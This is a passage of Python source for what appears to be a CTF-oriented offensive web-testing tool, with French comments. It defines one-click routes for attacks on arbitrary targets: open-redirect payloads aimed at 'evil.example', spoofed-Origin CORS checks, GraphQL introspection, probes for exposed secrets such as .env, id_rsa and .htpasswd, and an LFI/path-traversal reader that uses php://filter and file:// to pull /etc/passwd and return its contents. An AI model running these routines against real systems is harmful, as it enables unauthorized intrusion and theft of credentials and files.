        name, value = name_b.decode(errors="replace"), value_b.decode(errors="replace")
        if name.lower() == "set-cookie":
            set_cookies.append(value)
        elif name.lower() not in web_tools.PROXY_SKIP_RESPONSE_HEADERS:
            out_headers[name] = value

    out = Response(content=content, status_code=resp.status_code, headers=out_headers,
                    media_type=ctype or None)
    for sc in set_cookies:
        out.headers.append("set-cookie", web_tools.rewrite_set_cookie_for_proxy(sc, ns))
    # Même ouverte directement dans un onglet (hors de l'iframe sandboxée),
    # la page cible reste dans une origine opaque : son JS ne peut jamais
    # parler à l'API de l'appli comme s'il en faisait partie.
    out.headers["content-security-policy"] = "sandbox allow-scripts allow-forms allow-popups allow-modals"
    return out


# ── bibliothèque de payloads prêts à l'emploi ──────────────────────────────
from .. import payload_library as _payloads  # noqa: E402


@router.get("/payloads")
def payloads_library(q: str = ""):
    """Payloads classés par type de faille, prêts à copier ou à envoyer sur
    la cible active. Filtre optionnel ?q=."""
    return _payloads.get_library(q)


# ════════════════════════════════════════════════════════════════════════
# Familles supplémentaires, un clic, peu de paramètres : open redirect,
# CORS mal configuré, introspection GraphQL, fichiers sensibles exposés.
# Toutes en httpx pur (pas d'outil externe requis), via le proxy Caido si
# demandé, et elles cherchent un flag dans ce qu'elles récupèrent.
# ════════════════════════════════════════════════════════════════════════

_EVIL_HOST = "evil.example"
_OPEN_REDIRECT_PAYLOADS = [
    f"https://{_EVIL_HOST}/", f"//{_EVIL_HOST}/", f"/\\{_EVIL_HOST}",
    f"https:/{_EVIL_HOST}", f"https:{_EVIL_HOST}", f"http://{_EVIL_HOST}",
    f"////{_EVIL_HOST}", f"https://{_EVIL_HOST}%2f..", f"https://localhost@{_EVIL_HOST}",
]


class OpenRedirectBody(BaseModel):
    url_template: str  # contient {PAYLOAD} à la place de la valeur de redirection
    cookie: str | None = None
    via_caido: bool = False


@router.post("/open-redirect")
async def open_redirect_route(body: OpenRedirectBody):
    """Teste une redirection ouverte : remplace {PAYLOAD} par des URLs qui
    pointent vers un hôte externe et regarde si le serveur renvoie une
    redirection (ou une méta/JS) vers cet hôte, sans la suivre."""
    if "{PAYLOAD}" not in body.url_template:
        raise HTTPException(400, "l'URL doit contenir {PAYLOAD} à l'endroit de la valeur de redirection (ex: /go?next={PAYLOAD})")
    hdrs = {"Cookie": body.cookie} if body.cookie else {}
    results = []
    vulnerable = []
    async with web_tools.make_client(body.via_caido) as client:
        for p in _OPEN_REDIRECT_PAYLOADS:
            url = body.url_template.replace("{PAYLOAD}", p)
            try:
                resp = await client.get(url, headers=hdrs, follow_redirects=False, timeout=15)
            except Exception as e:  # noqa: BLE001
                results.append({"payload": p, "erreur": str(e)})
                continue
            loc = resp.headers.get("location", "")
            meta = ""
            if resp.status_code == 200 and _EVIL_HOST in resp.text[:4000]:
                m = re.search(r'(?:url=|location(?:\.href)?\s*=\s*["\']?)([^"\'>\s]+)', resp.text[:4000], re.I)
                meta = m.group(1) if m else "(méta/JS)"
            hit = (_EVIL_HOST in loc) or bool(meta)
            row = {"payload": p, "status": resp.status_code, "location": loc or None}
            if meta:
                row["meta_ou_js"] = meta
            results.append(row)
            if hit:
                vulnerable.append(p)
    verdict = (f"Redirection ouverte confirmée : {len(vulnerable)} charge(s) renvoient vers {_EVIL_HOST} "
               f"(ex: {vulnerable[0]})." if vulnerable
               else f"Pas de redirection externe détectée vers {_EVIL_HOST}. Vérifie que {{PAYLOAD}} est bien sur le paramètre de redirection.")
    return {"verdict": verdict, "vulnerable": vulnerable, "essais": results}


class CorsBody(BaseModel):
    url: str
    cookie: str | None = None
    via_caido: bool = False


@router.post("/cors-check")
async def cors_check_route(body: CorsBody):
    """Détecte un CORS mal configuré : envoie plusieurs en-têtes Origin et
    regarde si le serveur renvoie Access-Control-Allow-Origin reflété (ou
    *, ou null), surtout combiné avec Allow-Credentials."""
    base_hdrs = {"Cookie": body.cookie} if body.cookie else {}
    tests = {
        "origine reflétée": f"https://{_EVIL_HOST}",
        "origine null": "null",
        "sous-domaine suffixe": f"https://{urllib.parse.urlparse(body.url).hostname or 'cible'}.{_EVIL_HOST}",
    }
    rows = []
    findings = []
    async with web_tools.make_client(body.via_caido) as client:
        for name, origin in tests.items():
            try:
                resp = await client.get(body.url, headers={**base_hdrs, "Origin": origin}, timeout=15)
            except Exception as e:  # noqa: BLE001
                rows.append({"test": name, "origin": origin, "erreur": str(e)})
                continue
            acao = resp.headers.get("access-control-allow-origin")
            acac = (resp.headers.get("access-control-allow-credentials") or "").lower() == "true"
            rows.append({"test": name, "origin": origin, "allow_origin": acao, "allow_credentials": acac})
            if acao == origin and origin != "null":
                findings.append(f"reflète l'origine attaquante ({origin})" + (" AVEC credentials : vol de session possible" if acac else ""))
            elif acao == "null" and origin == "null":
                findings.append("accepte Origin: null" + (" avec credentials" if acac else ""))
            elif acao == "*" and acac:
                findings.append("joker * combiné à credentials (configuration invalide, mais révélatrice)")
    verdict = ("CORS mal configuré : " + " ; ".join(findings)) if findings else "Pas de CORS exploitable détecté sur cette URL."
    return {"verdict": verdict, "problemes": findings, "tests": rows}


class GraphqlBody(BaseModel):
    url: str
    cookie: str | None = None
    via_caido: bool = False


_GRAPHQL_INTROSPECTION = (
    '{"query":"query{__schema{queryType{name} mutationType{name} '
    'types{name kind fields{name}}}}"}'
)


@router.post("/graphql-introspect")
async def graphql_introspect_route(body: GraphqlBody):
    """Tente une introspection GraphQL : si elle est activée (fréquent), on
    récupère le schéma — types, requêtes et mutations — ce qui révèle les
    points d'entrée à attaquer (souvent un champ "flag" ou "user")."""
    hdrs = {"Content-Type": "application/json"}
    if body.cookie:
        hdrs["Cookie"] = body.cookie
    async with web_tools.make_client(body.via_caido) as client:
        resp, _elapsed, err = await web_tools.send_request(client, body.url, "POST", _GRAPHQL_INTROSPECTION, hdrs)
    if err or resp is None:
        raise HTTPException(400, f"requête échouée : {err}")
    import json as _json
    try:
        data = _json.loads(resp.text)
    except Exception:  # noqa: BLE001
        return {"verdict": f"Réponse non-JSON (statut {resp.status_code}) — ce n'est peut-être pas un endpoint GraphQL.",
                "status": resp.status_code, "apercu": resp.text[:1500]}
    schema = (data.get("data") or {}).get("__schema")
    if not schema:
        return {"verdict": "Introspection désactivée ou refusée (pas de __schema dans la réponse).",
                "status": resp.status_code, "apercu": resp.text[:1500]}
    types = [t for t in schema.get("types", []) if not (t.get("name") or "").startswith("__")]
    query_type = (schema.get("queryType") or {}).get("name")
    mutation_type = (schema.get("mutationType") or {}).get("name")
    def _fields_of(tn):
        t = next((x for x in types if x.get("name") == tn), None)
        return [f["name"] for f in (t.get("fields") or [])] if t else []
    found = web_tools.find_flag_hints(resp.text)
    return {
        "verdict": f"Introspection activée : {len(types)} types exposés. "
                   + (f"Flag dans le schéma : {found['flags'][0]}" if found["flags"] else "Regarde les requêtes/mutations ci-dessous."),
        "query_type": query_type, "requetes": _fields_of(query_type),
        "mutation_type": mutation_type, "mutations": _fields_of(mutation_type),
        "types": [t["name"] for t in types],
        "flag_candidates": found["flags"],
    }


_SENSITIVE_PATHS = [
    ".git/HEAD", ".git/config", ".env", ".env.bak", ".env.local", "config.php.bak",
    "config.php~", "backup.zip", "backup.tar.gz", "www.zip", "site.zip", "db.sql",
    "dump.sql", "database.sql", ".DS_Store", "robots.txt", "sitemap.xml", ".htaccess",
    ".htpasswd", "phpinfo.php", "info.php", "server-status", "wp-config.php.bak",
    "composer.json", "package.json", ".svn/entries", ".git/index", "flag.txt",
    "admin/", "debug", "test.php", "web.config", "id_rsa", ".bash_history",
]


class SensitiveFilesBody(BaseModel):
    url: str  # base du site (ex: http://cible:8080/)
    cookie: str | None = None
    via_caido: bool = False


@router.post("/sensitive-files")
async def sensitive_files_route(body: SensitiveFilesBody):
    """Sonde une liste de fichiers/chemins qui ne devraient pas être publics
    (.git, .env, sauvegardes, robots.txt, dumps SQL...). Renvoie ceux qui
    répondent 200, avec taille et type, et cherche un flag dedans."""
    base = body.url if body.url.endswith("/") else body.url + "/"
    hdrs = {"Cookie": body.cookie} if body.cookie else {}
    hits = []
    flags = []
    async with web_tools.make_client(body.via_caido) as client:
        for path in _SENSITIVE_PATHS:
            target = urllib.parse.urljoin(base, path)
            try:
                resp = await client.get(target, headers=hdrs, follow_redirects=False, timeout=12)
            except Exception:  # noqa: BLE001
                continue
            if resp.status_code in (200, 206):
                ct = resp.headers.get("content-type", "")
                size = len(resp.content)
                found = web_tools.find_flag_hints(resp.text) if "text" in ct or "json" in ct or size < 50000 else {"flags": []}
                row = {"chemin": path, "status": resp.status_code, "taille": size, "type": ct or None}
                if found["flags"]:
                    row["flag"] = found["flags"][0]
                    flags.extend(found["flags"])
                hits.append(row)
    verdict = (f"{len(hits)} chemin(s) exposé(s)." + (f" Flag trouvé : {flags[0]}" if flags else "")
               if hits else "Aucun des chemins sensibles courants n'est exposé (statut 200).")
    return {"verdict": verdict, "exposes": hits, "flag_candidates": flags, "sondes": len(_SENSITIVE_PATHS)}


# ════════════════════════════════════════════════════════════════════════
# Lecture de fichier distant : se connecter à un serveur et tenter de lire un
# fichier qu'on ne devrait pas voir (LFI, traversée de répertoire, wrappers
# php://filter, file://). Renvoie le CONTENU trouvé, pas juste une détection.
# ════════════════════════════════════════════════════════════════════════
import base64 as _b64

_PASSWD_RE = re.compile(r"^[a-z_][a-z0-9_-]*:[^:]*:\d+:\d+:", re.M)


class ReadRemoteFileBody(BaseModel):
    url_template: str            # contient {PAYLOAD} à l'emplacement du chemin
    target_file: str = "/etc/passwd"
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    via_caido: bool = False


def _file_read_variants(target: str) -> list[str]:
    rel = target.lstrip("/")
    out = [target, rel]
    for d in range(1, 9):
        out.append("../" * d + rel)
    for d in range(2, 7):
        out.append("..%2f" * d + rel)       # traversée encodée
    out.append("....//" * 4 + rel)           # contournement de filtre naïf
    out.append("file://" + target)
    out.append(f"php://filter/convert.base64-encode/resource={target}")
    out.append(f"php://filter/convert.base64-encode/resource={rel}")
    seen, uniq = set(), []
    for p in out:
        if p not in seen:
            seen.add(p); uniq.append(p)
    return uniq


def _looks_like_file(target: str, text: str) -> bool:
    if "passwd" in target:
        return bool(_PASSWD_RE.search(text))  # preuve forte exigée, pas de repli
    low = text.lstrip()[:400].lower()
    if low.startswith(("<!doctype", "<html")) and "root:" not in text:
        return False
    return len(text.strip()) > 0


@router.post("/read-remote-file")
async def read_remote_file_route(body: ReadRemoteFileBody):
    """Tente de lire `target_file` sur la cible via plusieurs techniques
    (chemin direct, traversée ../ et encodée, php://filter base64, file://)
    et renvoie le premier contenu plausible, décodé si besoin."""
    if "{PAYLOAD}" not in body.url_template:
        raise HTTPException(400, "l'URL doit contenir {PAYLOAD} à l'emplacement du nom de fichier (ex: ?page={PAYLOAD})")
    hdrs = dict(body.headers or {})
    if body.cookie:
        hdrs["Cookie"] = body.cookie
    attempts, best = [], None
    async with web_tools.make_client(body.via_caido) as client:
        # référence : un chemin bidon, pour reconnaître la réponse « normale »
        # et ne pas crier victoire quand le paramètre est simplement ignoré.
        base_payload = f"zz_nonexistent_{secrets.token_hex(4)}_zz"
        base_url = body.url_template.replace("{PAYLOAD}", base_payload)
        base_data = body.data_template.replace("{PAYLOAD}", base_payload) if body.data_template else None
        base_resp, _e, _err = await web_tools.send_request(client, base_url, body.method, base_data, hdrs, None, payload=base_payload)
        baseline = (base_resp.text if base_resp is not None else "").strip()
        for p in _file_read_variants(body.target_file):
            url = body.url_template.replace("{PAYLOAD}", p)
            data = body.data_template.replace("{PAYLOAD}", p) if body.data_template else None
            resp, _elapsed, err = await web_tools.send_request(client, url, body.method, data, hdrs, None, payload=p)
            if err or resp is None:
                attempts.append({"payload": p, "erreur": err}); continue
            text = resp.text
            decoded, via = text, "direct"
            if p.startswith("php://filter"):
                try:
                    decoded = _b64.b64decode(re.sub(r"\s", "", text)).decode("latin1"); via = "php://filter (base64)"
                except Exception:  # noqa: BLE001
                    decoded = text
            differs = decoded.strip() != baseline
            hit = _looks_like_file(body.target_file, decoded) and differs
            found = web_tools.find_flag_hints(decoded)
            row = {"payload": p, "status": resp.status_code, "taille": len(text), "plausible": hit}
            if found["flags"]:
                row["flag"] = found["flags"][0]
            attempts.append(row)
            if hit and best is None:
                best = {"payload": p, "technique": via, "contenu": decoded[:4000],
                        "flag_candidates": found["flags"]}
    if best:
        verdict = (f"Fichier lu via {best['technique']} ({best['payload']})."
                   + (f" Flag : {best['flag_candidates'][0]}" if best.get("flag_candidates") else ""))
        return {"verdict": verdict, **best, "essais": attempts}
    return {"verdict": f"Aucune technique n'a permis de lire {body.target_file} (regarde les essais : un statut 200 inhabituel peut quand même valoir le coup).",
            "essais": attempts}
